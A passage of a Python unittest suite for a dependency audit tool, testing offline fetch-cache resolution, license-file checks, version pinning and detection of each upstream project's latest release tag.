        audit.local_source_tree = lambda dep: None
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))
        empty = Path(self.enterContext(tempfile.TemporaryDirectory()))
        cache = audit.FETCHCONTENT_CACHE
        audit.FETCHCONTENT_CACHE = empty
        self.addCleanup(lambda: setattr(audit, "FETCHCONTENT_CACHE", cache))
        self.assertEqual(audit.verify_offline_fetch(self.OFFLINE_DEP), ("unverified", []))
        self.assertEqual(audit.verify_offline_fetch({"name": "y"}), ("not-required", []))

    def test_offline_fetch_finds_the_cache_entry_by_name_and_ref_prefix(self) -> None:
        original = audit.local_source_tree
        audit.local_source_tree = lambda dep: None
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))
        cache_dir = Path(self.enterContext(tempfile.TemporaryDirectory()))
        cache = audit.FETCHCONTENT_CACHE
        audit.FETCHCONTENT_CACHE = cache_dir
        self.addCleanup(lambda: setattr(audit, "FETCHCONTENT_CACHE", cache))
        (cache_dir / ("x-abc" + "0" * 37)).mkdir()
        (cache_dir / "x-def0").mkdir()
        self.assertEqual(audit.offline_fetch_tree(self.OFFLINE_DEP, {"cache_name": "x"}).name,
                         "x-abc" + "0" * 37)
        (cache_dir / "x-abc1").mkdir()  # two candidates: ambiguous, so unverified
        self.assertIsNone(audit.offline_fetch_tree(self.OFFLINE_DEP, {"cache_name": "x"}))

    def _no_trees(self) -> None:
        original = audit.local_source_tree
        audit.local_source_tree = lambda dep: None
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))
        cache = audit.FETCHCONTENT_CACHE
        audit.FETCHCONTENT_CACHE = Path(self.enterContext(tempfile.TemporaryDirectory()))
        self.addCleanup(lambda: setattr(audit, "FETCHCONTENT_CACHE", cache))
        build = audit.BUILD_DIR
        self.addCleanup(lambda: setattr(audit, "BUILD_DIR", build))

    def test_require_offline_trees_fails_when_the_tree_is_absent(self) -> None:
        self._no_trees()
        with contextlib.redirect_stdout(io.StringIO()) as out:
            self.assertEqual(audit.offline_fetch_main([self.OFFLINE_DEP], require_trees=True), 1)
        self.assertIn("NOT VERIFIED", out.getvalue())
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(audit.offline_fetch_main([self.OFFLINE_DEP], require_trees=False), 0)
            self.assertEqual(audit.offline_fetch_main([{"name": "y"}], require_trees=True), 1)

    def test_a_configured_build_names_the_tree_it_used(self) -> None:
        self._no_trees()
        build = Path(self.enterContext(tempfile.TemporaryDirectory()))
        tree = build / "src-x"
        (tree / "rt").mkdir(parents=True)
        (tree / "rt" / "Fetch.cmake").write_text(self.FETCH + 'file(DOWNLOAD "u" "f")\n')
        (build / "CMakeCache.txt").write_text(f"x_SOURCE_DIR:STATIC={tree}\n")
        audit.BUILD_DIR = build
        status, problems = audit.verify_offline_fetch(self.OFFLINE_DEP)
        self.assertEqual(status, "verified")
        self.assertIn("rt/Fetch.cmake:3", problems[0])

    def test_full_audit_fails_on_absent_trees_only_when_required(self) -> None:
        self._no_trees()
        original = audit.load_manifest
        audit.load_manifest = lambda: [{**self.OFFLINE_DEP, "license": "MIT", "source_kind": "fetchcontent",
                                        "documented_in_dependencies_md": False,
                                        "documented_in_notice_md": False}]
        self.addCleanup(lambda: setattr(audit, "load_manifest", original))
        uncovered = audit.find_uncovered_declarations
        audit.find_uncovered_declarations = lambda *a, **k: []
        self.addCleanup(lambda: setattr(audit, "find_uncovered_declarations", uncovered))
        for flags, expected in ((["--verify-licenses"], 0),
                                (["--verify-licenses", "--require-offline-trees"], 1)):
            with self.subTest(flags=flags), unittest.mock.patch.object(
                    sys, "argv", ["audit.py", *flags]), contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(audit.main(), expected)

    def test_webgpu_is_held_to_the_offline_fetch_contract(self) -> None:
        dep = next(d for d in audit.load_manifest() if d["name"] == "WebGPU-distribution")
        self.assertEqual(dep.get("offline_fetch"), {"cache_name": "webgpu"})

    def test_missing_tree_reports_unverified_not_pass(self) -> None:
        """An absent tree is not evidence of a correct license."""
        original = audit.local_source_tree
        audit.local_source_tree = lambda dep: None
        self.addCleanup(lambda: setattr(audit, "local_source_tree", original))

        status, problems = audit.verify_dep_license({"name": "x", "license": "MIT"})
        self.assertEqual(status, "unverified")
        self.assertEqual(problems, [])

    def test_external_tree_wins_over_stale_cache_entry(self) -> None:
        """external/<dep> is what the build compiles. A cache holding an older
        ref of the same dependency must not shadow it — that made the audit
        verify a version the repo does not use."""
        base = Path(self.enterContext(tempfile.TemporaryDirectory()))
        external = base / "external"
        (external / "widget").mkdir(parents=True)
        cache = base / "cache"
        (cache / "widget-v1.0.0").mkdir(parents=True)

        originals = (audit.EXTERNAL_DIR, audit.FETCHCONTENT_CACHE)
        audit.EXTERNAL_DIR, audit.FETCHCONTENT_CACHE = external, cache
        self.addCleanup(
            lambda: setattr(audit, "EXTERNAL_DIR", originals[0])
            or setattr(audit, "FETCHCONTENT_CACHE", originals[1])
        )

        tree = audit.local_source_tree(
            {"name": "widget", "version": "v1.0.0", "external_names": ["widget"]}
        )
        self.assertEqual(tree, external / "widget")

    def test_cache_hit_must_match_the_pinned_version(self) -> None:
        """The cache accumulates every ref ever fetched, so a name match alone
        would verify whichever version happened to be lying around."""
        base = Path(self.enterContext(tempfile.TemporaryDirectory()))
        external = base / "external"
        external.mkdir()
        cache = base / "cache"
        (cache / "widget-v1.0.0").mkdir(parents=True)

        originals = (audit.EXTERNAL_DIR, audit.FETCHCONTENT_CACHE)
        audit.EXTERNAL_DIR, audit.FETCHCONTENT_CACHE = external, cache
        self.addCleanup(
            lambda: setattr(audit, "EXTERNAL_DIR", originals[0])
            or setattr(audit, "FETCHCONTENT_CACHE", originals[1])
        )

        dep = {"name": "widget", "external_names": ["widget"]}
        self.assertEqual(
            audit.local_source_tree({**dep, "version": "v1.0.0"}), cache / "widget-v1.0.0"
        )
        self.assertIsNone(audit.local_source_tree({**dep, "version": "v2.0.0"}))

    def test_multi_hyphen_ref_resolves(self) -> None:
        """Cache dirs are "<name>-<ref>" and refs contain hyphens, so the ref
        is stripped using the pinned version rather than by splitting on "-"."""
        base = Path(self.enterContext(tempfile.TemporaryDirectory()))
        external = base / "external"
        external.mkdir()
        cache = base / "cache"
        (cache / "sdl3-release-3.2.12").mkdir(parents=True)

        originals = (audit.EXTERNAL_DIR, audit.FETCHCONTENT_CACHE)
        audit.EXTERNAL_DIR, audit.FETCHCONTENT_CACHE = external, cache
        self.addCleanup(
            lambda: setattr(audit, "EXTERNAL_DIR", originals[0])
            or setattr(audit, "FETCHCONTENT_CACHE", originals[1])
        )

        tree = audit.local_source_tree(
            {"name": "SDL3", "version": "release-3.2.12", "external_names": ["sdl3"]}
        )
        self.assertEqual(tree, cache / "sdl3-release-3.2.12")

    def test_vst3_pin_is_the_mit_relicensed_tag(self) -> None:
        """Every tag before v3.8.0 offers only "Steinberg VST3 License OR
        GPLv3"; Pulp redistributes these headers in its MIT SDK artifacts."""
        dep = next(
            d for d in audit.load_manifest() if d["name"] == "VST3 SDK"
        )
        self.assertEqual(dep["license"], "MIT")
        self.assertEqual(dep["upstream"]["ref"], dep["version"])
        match = re.fullmatch(r"v(\d+)\.(\d+)\.(\d+)_build_\d+", dep["version"])
        self.assertIsNotNone(match, dep["version"])
        self.assertGreaterEqual(tuple(int(part) for part in match.groups()), (3, 8, 0))

    def test_license_files_deduplicated_on_case_insensitive_filesystems(self) -> None:
        """macOS resolves LICENSE.txt and license.txt to one file, which
        otherwise gets scanned and reported twice."""
        tree = Path(self.enterContext(tempfile.TemporaryDirectory()))
        (tree / "LICENSE.txt").write_text("MIT License\n")
        found = audit.find_license_files(tree)
        self.assertEqual(len(found), 1)


class UpstreamLatestDetectionTests(unittest.TestCase):
    """The audit once reported every dependency as current while sixteen had
    drifted. Each test here pins one of the reasons it could say that."""

    def test_ls_remote_options_precede_the_repository(self) -> None:
        """`git ls-remote <repo> --tags` treats --tags as a ref pattern and
        matches nothing, so every repository looked tagless and therefore
        current. The flag has to come before the URL."""
        seen: list[list[str]] = []

        def fake_run(cmd, **kwargs):  # noqa: ANN001, ANN003
            seen.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

        with unittest.mock.patch.object(subprocess, "run", fake_run):
            audit.run_git_ls_remote("https://example.invalid/x.git", "refs/tags/*",
                                    options=("--tags",))
        self.assertLess(seen[0].index("--tags"), seen[0].index("https://example.invalid/x.git"))

    def test_two_component_tags_are_versions(self) -> None:
        """pugixml ships `1.14`. Requiring a patch component made those tags
        invisible, which read as "no releases" rather than "behind"."""
        self.assertIsNotNone(audit.SEMVER_RE.search("1.14"))
        self.assertEqual(audit.SEMVER_RE.search("v3.16.0").groups(), ("3", "16", "0"))

    def test_date_shaped_tags_never_win(self) -> None:
        """Yoga's `v2017.02.07.00` parses as (2017, 2, 7) and outranks its real
        latest `v3.2.1` forever — a drift signal someone might act on."""
        self.assertEqual(
            audit.latest_semver_tag_from_refs(
                ["refs/tags/v2017.02.07.00", "refs/tags/v3.2.1", "refs/tags/v3.1.0"]),
            "v3.2.1")

    def test_tag_pattern_ignores_another_projects_tags(self) -> None:
        """jdx/mise also tags sub-crates. Its real releases are year-shaped, so
        the date filter drops all of them and `mise-sigstore-v0.1.0` would win
        unless the upstream's own tag pattern restricts the scan."""
        refs = ["refs/tags/mise-sigstore-v0.1.0", "refs/tags/v2026.10.12",
                "refs/tags/v2026.10.8", "refs/tags/vfox-v1.4.0",
                # A sub-crate on its own calendar version, newer than mise's.
                "refs/tags/aqua-registry-v2026.11.0"]
        self.assertEqual(
            audit.latest_semver_tag_from_refs(refs, r"v\d{4}\.\d{1,2}\.\d{1,3}"),
            "v2026.10.12")
        self.assertNotIn(audit.latest_semver_tag_from_refs(refs), ("v2026.10.12", "v2026.10.8"))

    def test_tag_pattern_rejects_a_sub_crate_release_from_the_api(self) -> None:
        dep = {"repository": "https://github.com/jdx/mise",
               "upstream": {"kind": "git-tag", "ref": "v2026.10.11",
                            "tag_pattern": r"v\d{4}\.\d{1,2}\.\d{1,3}"}}
        refs = "\n".join(f"sha\trefs/tags/{t}" for t in
                         ("mise-sigstore-v0.1.0", "aqua-registry-v2026.11.0",
                          "v2026.10.11", "v2026.10.12"))
        with unittest.mock.patch.object(audit, "github_latest_release",
                                        return_value="mise-sigstore-v0.1.0"), \
             unittest.mock.patch.object(audit, "run_git_ls_remote",
                                        side_effect=["sha\trefs/tags/v2026.10.11", refs]):
            self.assertEqual(
                audit.upstream_status(dep),
                "present; latest=v2026.10.12 (tag-order guess; releases API answer "
                "mise-sigstore-v0.1.0 is outside tag_pattern)")

    def test_tag_pattern_must_match_the_whole_tag(self) -> None:
        """A tag that only starts like a release (`v2026.10.13x`) is not one."""
        refs = ["refs/tags/v2026.10.12", "refs/tags/v2026.10.13x",
                "refs/tags/xv2026.10.14"]
        self.assertEqual(
            audit.latest_semver_tag_from_refs(refs, r"v\d{4}\.\d{1,2}\.\d{1,3}"),
            "v2026.10.12")

    def test_api_answer_must_match_the_whole_tag_pattern(self) -> None:
        dep = {"repository": "https://github.com/jdx/mise",
               "upstream": {"kind": "git-tag", "ref": "v2026.10.11",
                            "tag_pattern": r"v\d{4}\.\d{1,2}\.\d{1,3}"}}
        refs = "\n".join(f"sha\trefs/tags/{t}" for t in ("v2026.10.11", "v2026.10.12"))
        with unittest.mock.patch.object(audit, "github_latest_release",
                                        return_value="v2026.10.13x"), \
             unittest.mock.patch.object(audit, "run_git_ls_remote",
                                        side_effect=["sha\trefs/tags/v2026.10.11", refs]):
            self.assertTrue(audit.upstream_status(dep).startswith("present; latest=v2026.10.12 "))

    def test_an_invalid_tag_pattern_fails_only_its_own_row(self) -> None:
        dep = {"repository": "https://github.com/jdx/mise",
               "upstream": {"kind": "git-tag", "ref": "v2026.10.11", "tag_pattern": "v(\\d"}}
        with unittest.mock.patch.object(audit, "github_latest_release",
                                        return_value="v2026.10.12"), \
             unittest.mock.patch.object(audit, "run_git_ls_remote",
                                        return_value="sha\trefs/tags/v2026.10.11"):
            status = audit.upstream_status(dep)
        self.assertTrue(status.startswith("present; invalid tag_pattern: "), status)

    def test_tag_pattern_holds_when_the_releases_api_is_unavailable(self) -> None:
        """The fallback the year filter broke for mise: with the API down, the
        tag order alone has to find the project's own latest release."""
        dep = {"repository": "https://github.com/jdx/mise",
               "upstream": {"kind": "git-tag", "ref": "v2026.10.11",
                            "tag_pattern": r"v\d{4}\.\d{1,2}\.\d{1,3}"}}
        refs = "\n".join(f"sha\trefs/tags/{t}" for t in
                         ("mise-sigstore-v0.1.0", "aqua-registry-v2026.11.0",
                          "v2026.10.11", "v2026.10.12"))
        with unittest.mock.patch.object(audit, "github_latest_release",
                                        side_effect=audit.ReleaseLookupUnavailable("403")), \
             unittest.mock.patch.object(audit, "run_git_ls_remote",
                                        side_effect=["sha\trefs/tags/v2026.10.11", refs]):
            self.assertEqual(
                audit.upstream_status(dep),
                "present; latest=v2026.10.12 (tag-order guess; releases API unavailable: 403)")

    def test_highest_real_release_wins(self) -> None:
        self.assertEqual(
            audit.latest_semver_tag_from_refs(
                ["refs/tags/1.14", "refs/tags/v1.16", "refs/tags/v1.9"]),
            "v1.16")

    def test_no_version_shaped_tags_reports_nothing_rather_than_guessing(self) -> None:
        self.assertIsNone(audit.latest_semver_tag_from_refs(["refs/tags/nightly", ""]))

    def test_prereleases_are_not_latest(self) -> None:
        """A release candidate sorts above the release it precedes, so an
        unfiltered scan recommends upgrading to software not yet shipped."""
        self.assertEqual(
            audit.latest_semver_tag_from_refs(
                ["refs/tags/v4.2.0", "refs/tags/v4.3.0-rc1", "refs/tags/v4.3.0-beta"]),
            "v4.2.0")
        for tag in ("v4.2.0", "mbedtls-4.2.0", "1.14"):
            self.assertNotRegex(tag, audit.PRERELEASE_RE)

    def test_repo_regex_handles_the_url_forms_in_the_manifest(self) -> None:
        for url in ("https://github.com/facebook/yoga.git",
                    "https://github.com/facebook/yoga",
                    "git@github.com:facebook/yoga.git"):
            match = audit.GITHUB_REPO_RE.search(url)
            self.assertIsNotNone(match, url)
            self.assertEqual(match.groups(), ("facebook", "yoga"))

    def test_no_releases_falls_back_quietly(self) -> None:
        """CLAP publishes tags but not releases. That is a real answer, so the
        tag heuristic takes over with no caveat."""
        def fake_open(*_args, **_kwargs):
            raise urllib.error.HTTPError("u", 404, "Not Found", {}, None)

        with unittest.mock.patch.object(urllib.request, "urlopen", fake_open):
            self.assertIsNone(audit.github_latest_release("https://github.com/free-audio/clap.git"))

    def test_rate_limit_is_never_silently_a_clean_bill(self) -> None:
        """Unauthenticated GitHub 403s after ~60 requests. Swallowing that and
        printing the tag guess as fact is how a stale audit looks green."""
        def fake_open(*_args, **_kwargs):
            raise urllib.error.HTTPError("u", 403, "rate limit exceeded", {}, None)

        with unittest.mock.patch.object(urllib.request, "urlopen", fake_open):
            with self.assertRaises(audit.ReleaseLookupUnavailable):
                audit.github_latest_release("https://github.com/catchorg/Catch2.git")


if __name__ == "__main__":
    unittest.main()
